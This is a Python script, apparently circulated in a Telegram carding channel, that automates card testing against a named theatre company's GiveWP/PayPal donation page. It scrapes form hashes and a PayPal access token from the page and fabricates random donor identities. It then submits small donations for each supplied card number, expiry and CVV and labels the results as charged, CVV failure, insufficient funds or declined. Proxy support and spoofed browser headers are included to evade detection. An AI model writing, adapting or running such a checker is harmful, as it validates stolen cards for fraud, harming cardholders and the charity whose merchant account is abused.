"""
╔══════════════════════════════════════════════════════════════════════╗
║  PAYPAL COMMERCE CHECKER — 𝙊𝘽𝙀𝙄𝘿𝘼 ☠                                  ║
║  المطور: @VT_TS  |  القناة: @Obeidachkbot                            ║
║  © جميع الحقوق محفوظة                                                ║
╚══════════════════════════════════════════════════════════════════════╝

فحص بطاقات عبر متجر Atlantic City Theatre Company (GiveWP + PayPal Commerce).
"""

import requests
import re
import base64
import random
import string
import time
import sys
import os
from typing import Optional, Tuple, Dict

try:
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    import cloudscraper
    import user_agent
    from requests_toolbelt.multipart.encoder import MultipartEncoder
    from colorama import Fore, Back, Style, init
    init(autoreset=True)
except ImportError:
    import subprocess
    subprocess.check_call([sys.executable, "-m", "pip", "install",
                           "urllib3", "cloudscraper", "user-agent",
                           "requests-toolbelt", "colorama"])
    print("Restart the script.")
    sys.exit(0)

# ─────────────────── إعدادات ───────────────────
SITE = "https://atlanticcitytheatrecompany.com"
DONATE_URL = f"{SITE}/donations/donate/"
ADMIN_AJAX = f"{SITE}/wp-admin/admin-ajax.php"
PAYPAL_API = "https://cors.api.paypal.com/v2/checkout/orders"

PAYPAL_CREDIT  = "𝙊𝘽𝙀𝙄𝘿𝘼 ☠ PayPal Commerce Checker"
PAYPAL_CHANNEL = "@Obeidachkbot"
PAYPAL_DEV     = "@VT_TS"

# للتوافق مع bot.py
BKEE_CREDIT  = PAYPAL_CREDIT
BKEE_CHANNEL = PAYPAL_CHANNEL
BKEE_DEV     = PAYPAL_DEV


# ─────────────────── قوائم البيانات ───────────────────
FIRST_NAMES = ["James", "John", "Robert", "Michael", "William", "David",
               "Richard", "Joseph", "Thomas", "Charles"]
LAST_NAMES = ["Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia",
              "Miller", "Davis", "Rodriguez", "Martinez"]
CITIES = ["New York", "Los Angeles", "Chicago", "Houston", "Phoenix",
          "Philadelphia", "San Antonio", "San Diego", "Dallas", "San Jose"]
STATES = ["AL", "AK", "AZ", "AR", "CA", "CO", "CT", "DE", "FL", "GA",
          "HI", "ID", "IL", "IN", "IA", "KS", "KY", "LA", "ME", "MD",
          "MA", "MI", "MN", "MS", "MO", "MT", "NE", "NV", "NH", "NJ",
          "NM", "NY", "NC", "ND", "OH", "OK", "OR", "PA", "RI", "SC",
          "SD", "TN", "TX", "UT", "VT", "VA", "WA", "WV", "WI", "WY"]
STREET_NAMES = ["Main", "Oak", "Pine", "Maple", "Cedar", "Elm",
                "Washington", "Lake", "Hill", "Park"]

# ─────────────────── خريطة النتائج ───────────────────
DECLINE_CODES = {
    "DO_NOT_HONOR": "DECLINED",
    "ACCOUNT_CLOSED": "DECLINED",
    "PAYER_ACCOUNT_LOCKED_OR_CLOSED": "DECLINED",
    "LOST_OR_STOLEN": "DECLINED",
    "SUSPECTED_FRAUD": "DECLINED",
    "INVALID_ACCOUNT": "DECLINED",
    "REATTEMPT_NOT_PERMITTED": "DECLINED",
    "ACCOUNT_BLOCKED_BY_ISSUER": "DECLINED",
    "ORDER_NOT_APPROVED": "DECLINED",
    "PICKUP_CARD_SPECIAL_CONDITIONS": "DECLINED",
    "PAYER_CANNOT_PAY": "DECLINED",
    "GENERIC_DECLINE": "DECLINED",
    "COMPLIANCE_VIOLATION": "DECLINED",
    "TRANSACTION_NOT_PERMITTED": "DECLINED",
    "PAYMENT_DENIED": "DECLINED",
    "INVALID_TRANSACTION": "DECLINED",
    "RESTRICTED_OR_INACTIVE_ACCOUNT": "DECLINED",
    "SECURITY_VIOLATION": "DECLINED",
    "DECLINED_DUE_TO_UPDATED_ACCOUNT": "DECLINED",
    "INVALID_OR_RESTRICTED_CARD": "DECLINED",
    "EXPIRED_CARD": "DECLINED",
    "CRYPTOGRAPHIC_FAILURE": "DECLINED",
    "TRANSACTION_CANNOT_BE_COMPLETED": "DECLINED",
    "TX_ATTEMPTS_EXCEED_LIMIT": "DECLINED",
    "CVV2_FAILURE": "CVV",
    "INSUFFICIENT_FUNDS": "FUNDS",
    "DECLINED_PLEASE_RETRY": "RETRY",
}


def _gen_random_data():
    first_name = random.choice(FIRST_NAMES)
    last_name = random.choice(LAST_NAMES)
    email = f"{first_name.lower()}{last_name.lower()}{random.randint(100, 999)}@gmail.com"
    phone = f"{random.randint(200, 999)}{random.randint(200, 999)}{random.randint(1000, 9999)}"
    street_number = random.randint(100, 9999)
    street_name = random.choice(STREET_NAMES)
    street_type = random.choice(["St", "Ave", "Blvd", "Rd", "Ln"])
    street_address1 = f"{street_number} {street_name} {street_type}"
    street_address2 = f"{random.choice(['Apt', 'Unit', 'Suite'])} {random.randint(1, 999)}"
    city = random.choice(CITIES)
    state_abbr = random.choice(STATES)
    zip_code = f"{random.randint(10000, 99999)}"
    return {
        "first_name": first_name, "last_name": last_name, "email": email,
        "phone": phone, "street_address1": street_address1,
        "street_address2": street_address2, "city": city,
        "state_abbr": state_abbr, "zip_code": zip_code,
    }


def _build_headers(user_agent_str: str, content_type: Optional[str] = None) -> Dict[str, str]:
    h = {
        'authority': 'atlanticcitytheatrecompany.com',
        'accept': '*/*',
        'accept-language': 'en-US,en;q=0.9,ar;q=0.8',
        'cache-control': 'no-cache',
        'origin': SITE,
        'pragma': 'no-cache',
        'referer': DONATE_URL,
        'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'user-agent': user_agent_str,
    }
    if content_type:
        h['content-type'] = content_type
    return h


def check_card(card: str, amount: str = "5.00", proxy: Optional[str] = None) -> str:
    """
    فحص بطاقة عبر PayPal Commerce (GiveWP).
    - card: card|mm|yy|cvv
    - amount: مبلغ التبرع (افتراضي 5.00)
    - proxy: بروكسي اختياري
    Returns: نص النتيجة (مثل 'Thank You For Your Donation' أو 'DO_NOT_HONOR' ...)
    """
    try:
        parts = card.strip().split("|")
        if len(parts) < 4:
            return "Invalid card format ⚠️"
        n, mm, yy, cvc = parts[0], parts[1], parts[2], parts[3]
        if "20" in yy:
            yy = yy.split("20")[1]
        if len(mm) == 1:
            mm = "0" + mm

        d = _gen_random_data()
        first_name = d["first_name"]
        last_name = d["last_name"]
        email = d["email"]
        street_address1 = d["street_address1"]
        street_address2 = d["street_address2"]
        city = d["city"]
        state_abbr = d["state_abbr"]
        zip_code = d["zip_code"]

        user = user_agent.generate_user_agent()
        r = requests.session()
        r.verify = False
        if proxy:
            r.proxies = {"http": proxy, "https": proxy}

        # 1) GET donate page
        headers = {
            'authority': 'atlanticcitytheatrecompany.com',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'en-US,en;q=0.9,ar;q=0.8',
            'cache-control': 'no-cache',
            'pragma': 'no-cache',
            'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'cross-site',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
        }
        try:
            response = r.get(DONATE_URL, headers=headers, timeout=30)
        except requests.exceptions.ProxyError:
            return "Proxy error ⚠️"
        except requests.exceptions.Timeout:
            return "Timeout ⚠️"
        except Exception as e:
            return f"Connection error ⚠️ ({type(e).__name__})"

        try:
            ssa = re.search(r'name="give-form-hash" value="(.*?)"', response.text).group(1)
            ssa00 = re.search(r'name="give-form-id-prefix" value="(.*?)"', response.text).group(1)
            ss000a00 = re.search(r'name="give-form-id" value="(.*?)"', response.text).group(1)
            enc = re.search(r'"data-client-token":"(.*?)"', response.text).group(1)
            decoded_bytes = base64.b64decode(enc)
            dec = decoded_bytes.decode('utf-8')
            au = re.search(r'"accessToken":"(.*?)"', dec).group(1)
        except Exception as e:
            return f"Page parse error ⚠️ ({type(e).__name__})"

        # 2) First AJAX
        data = {
            'give-honeypot': '',
            'give-form-id-prefix': ssa00,
            'give-form-id': ss000a00,
            'give-form-title': '',
            'give-current-url': DONATE_URL,
            'give-form-url': DONATE_URL,
            'give-form-minimum': amount,
            'give-form-maximum': '999999.99',
            'give-form-hash': ssa,
            'give-price-id': 'custom',
            'give-amount': amount,
            'give_stripe_payment_method': '',
            'payment-mode': 'paypal-commerce',
            'give_first': first_name,
            'give_last': last_name,
            'give_email': email,
            'give_comment': '',
            'card_name': f"{first_name} {last_name}",
            'card_exp_month': '',
            'card_exp_year': '',
            'billing_country': 'US',
            'card_address': street_address1,
            'card_address_2': street_address2,
            'card_city': city,
            'card_state': state_abbr,
            'card_zip': zip_code,
            'give_action': 'purchase',
            'give-gateway': 'paypal-commerce',
            'action': 'give_process_donation',
            'give_ajax': 'true',
        }
        headers_ajax = _build_headers(
            'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
            'application/x-www-form-urlencoded; charset=UTF-8'
        )
        headers_ajax['x-requested-with'] = 'XMLHttpRequest'
        try:
            r.post(ADMIN_AJAX, headers=headers_ajax, data=data, timeout=30)
        except Exception as e:
            return f"AJAX1 error ⚠️ ({type(e).__name__})"

        # 3) Second AJAX — create order
        multipart_data = MultipartEncoder({
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, ssa00),
            'give-form-id': (None, ss000a00),
            'give-form-title': (None, ''),
            'give-current-url': (None, DONATE_URL),
            'give-form-url': (None, DONATE_URL),
            'give-form-minimum': (None, amount),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, ssa),
            'give-price-id': (None, 'custom'),
            'give-amount': (None, amount),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, first_name),
            'give_last': (None, last_name),
            'give_email': (None, email),
            'give_comment': (None, ''),
            'card_name': (None, f"{first_name} {last_name}"),
            'card_exp_month': (None, ''),
            'card_exp_year': (None, ''),
            'billing_country': (None, 'US'),
            'card_address': (None, street_address1),
            'card_address_2': (None, street_address2),
            'card_city': (None, city),
            'card_state': (None, state_abbr),
            'card_zip': (None, zip_code),
            'give-gateway': (None, 'paypal-commerce'),
        })
        headers_mp = _build_headers(
            'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
            multipart_data.content_type
        )
        try:
            response = r.post(
                ADMIN_AJAX,
                params={'action': 'give_paypal_commerce_create_order'},
                headers=headers_mp,
                data=multipart_data,
                timeout=30,
            )
            mero = response.json()['data']['id']
        except Exception as e:
            return f"Create order error ⚠️ ({type(e).__name__})"

        # 4) PayPal confirm-payment-source
        headers_paypal = {
            'authority': 'cors.api.paypal.com',
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9,ar;q=0.8',
            'authorization': f'Bearer {au}',
            'braintree-sdk-version': '3.32.0-payments-sdk-dev',
            'cache-control': 'no-cache',
            'content-type': 'application/json',
            'origin': 'https://assets.braintreegateway.com',
            'paypal-client-metadata-id': 'c183be26c76a1a27ecec4d4845656885',
            'pragma': 'no-cache',
            'referer': 'https://assets.braintreegateway.com/',
            'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'cross-site',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
        }
        json_data = {
            'payment_source': {
                'card': {
                    'number': n,
                    'expiry': f'20{yy}-{mm}',
                    'security_code': cvc,
                    'attributes': {
                        'verification': {'method': 'SCA_WHEN_REQUIRED'},
                    },
                },
            },
            'application_context': {'vault': False},
        }
        try:
            r.post(
                f'{PAYPAL_API}/{mero}/confirm-payment-source',
                headers=headers_paypal,
                json=json_data,
                timeout=30,
            )
        except Exception as e:
            return f"PayPal confirm error ⚠️ ({type(e).__name__})"

        # 5) Third AJAX — approve order
        multipart_data2 = MultipartEncoder({
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, ssa00),
            'give-form-id': (None, ss000a00),
            'give-form-title': (None, ''),
            'give-current-url': (None, DONATE_URL),
            'give-form-url': (None, DONATE_URL),
            'give-form-minimum': (None, amount),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, ssa),
            'give-price-id': (None, 'custom'),
            'give-amount': (None, amount),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, first_name),
            'give_last': (None, last_name),
            'give_email': (None, email),
            'give_comment': (None, ''),
            'card_name': (None, f"{first_name} {last_name}"),
            'card_exp_month': (None, ''),
            'card_exp_year': (None, ''),
            'billing_country': (None, 'US'),
            'card_address': (None, street_address1),
            'card_address_2': (None, street_address2),
            'card_city': (None, city),
            'card_state': (None, state_abbr),
            'card_zip': (None, zip_code),
            'give-gateway': (None, 'paypal-commerce'),
        })
        headers_mp2 = _build_headers(
            'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
            multipart_data2.content_type
        )
        try:
            response = r.post(
                ADMIN_AJAX,
                params={'action': 'give_paypal_commerce_approve_order', 'order': mero},
                headers=headers_mp2,
                data=multipart_data2,
                timeout=30,
            )
        except Exception as e:
            return f"Approve order error ⚠️ ({type(e).__name__})"

        text = response.text

        # 6) Parse result
        if 'true' in text:
            return "Thank You For Your Donation"
        for code, label in DECLINE_CODES.items():
            if code in text:
                return code
        try:
            result = response.json()['data']['error']
            return result
        except Exception:
            return "UNKNOWN_ERROR"

    except Exception as e:
        return f"ERROR: {type(e).__name__}"


def classify(result: str) -> Tuple[str, str]:
    """تصنيف النتيجة → (status, icon)."""
    low = (result or "").lower()
    if "thank you for your donation" in low:
        return "CHARGED", "✅"
    if "cvv2_failure" in low:
        return "CVV", "🔐"
    if "insufficient_funds" in low:
        return "FUNDS", "💸"
    if "declined_please_retry" in low:
        return "RETRY", "🔄"
    for code in DECLINE_CODES:
        if code.lower() in low:
            return "DECLINED", "❌"
    if "proxy" in low or "timeout" in low or "connection" in low or "error" in low:
        return "ERROR", "⚠️"
    return "UNKNOWN", "❓"


# ─────────────────── CLI للاختبار ───────────────────
if __name__ == "__main__":
    print(f"\n{'=' * 60}\n  {PAYPAL_CREDIT}\n{'=' * 60}")
    card = input("💳 Card (cc|mm|yy|cvv): ").strip()
    am = input("💰 Amount (default 5.00): ").strip() or "5.00"
    print("⏳ Checking...")
    t0 = time.time()
    r = check_card(card, am)
    el = round(time.time() - t0, 2)
    status, icon = classify(r)
    print(f"\n{icon} [{status}] {r} ({el}s)")
